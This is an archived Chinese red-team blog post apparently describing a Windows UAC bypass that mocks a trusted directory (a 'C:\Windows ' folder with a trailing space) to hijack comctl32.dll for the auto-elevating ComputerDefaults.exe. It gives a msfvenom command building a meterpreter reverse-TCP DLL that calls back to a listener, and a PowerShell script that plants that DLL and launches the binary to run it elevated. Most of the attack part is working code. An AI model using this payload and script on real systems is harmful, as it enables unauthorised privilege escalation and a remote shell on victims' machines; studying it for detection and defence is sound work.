---
title: UAC-bypass
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/UAC-bypass.html
published_at: '2018-11-21'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- windows
- ATT&CK
summary: 在C:\Windows\System32目录中并且AutoElevate为True的60个二进制文件中， 总共有13个可以用于带有Mocking可信目录的Hijacking DLL。 以下可以看到劫持的DLL 以下为原理图：
  msf生成dll 并开启MSF监听 劫持DLL并提权 <https://www.elladod...
license: 版权归原作者所有
content_hash: sha256:6af6d8797ee42b4ef5c12e661a86fea5e9a45d7bfbbce00fc77cf22d3cbbefb0
---

> **原文标题**：UAC-bypass
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/UAC-bypass.html>
> **发布日期**：2018-11-21 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/CD8096CC13519572206A2A4D89C7F85D.jpg)

在C:\Windows\System32目录中并且AutoElevate为True的60个二进制文件中， 总共有13个可以用于带有Mocking可信目录的Hijacking DLL。

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/0.png)

以下可以看到劫持的DLL

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/210F4334-57F7-47BE-9406-A1E6A875F977.png)

以下为原理图：

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/0_CsILMfmzl7N2Ix4L.png)

msf生成dll 并开启MSF监听

```stylus
msfvenom -p windows/x64/meterpreter/reverse_tcp lhost=10.0.0.117 lport=444 -f dll -o comctl32.dll
```

劫持DLL并提权

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/9426BD2577476617BBE1DFDC2520A663.jpg)

```stylus
$base = "amd64_microsoft.windows.common-controls_6595b64144ccf1df_6.0.17134.1_none_e4da93291059d8fb"
[ System.io.directory]::CreateDirectory("\\?\\c:\\Windows \\")
[ System.io.directory]:: CreateDirectory("C:\\Windows \\System32")
[ System.io.file]::Copy( "C:\Windows\System32\ComputerDefaults.exe","C:\Windows \System32\ComputerDefaults.exe" )
[ System.io.directory]::CreateDirectory( "C:\\Windows \\System32\\ComputerDefaults.exe.Local" )
[ System.io.directory]::CreateDirectory( "C:\\Windows \\System32\\ComputerDefaults.exe.Local\\$base" )
[ System.io.file]::Copy( "C:\Users\demon\Desktop\comctl32.dll", "c:\\Windows \\System32\\ComputerDefaults.exe.Local\\$base\comctl32.dll")
Start-Process "C:\Windows \System32\ComputerDefaults.exe"
```

<https://www.elladodelmal.com/2018/11/mocking-trusted-directory-uac-bypass-en.html>
<https://medium.com/tenable-techblog/uac-bypass-by-mocking-trusted-directories-24a96675f6e>
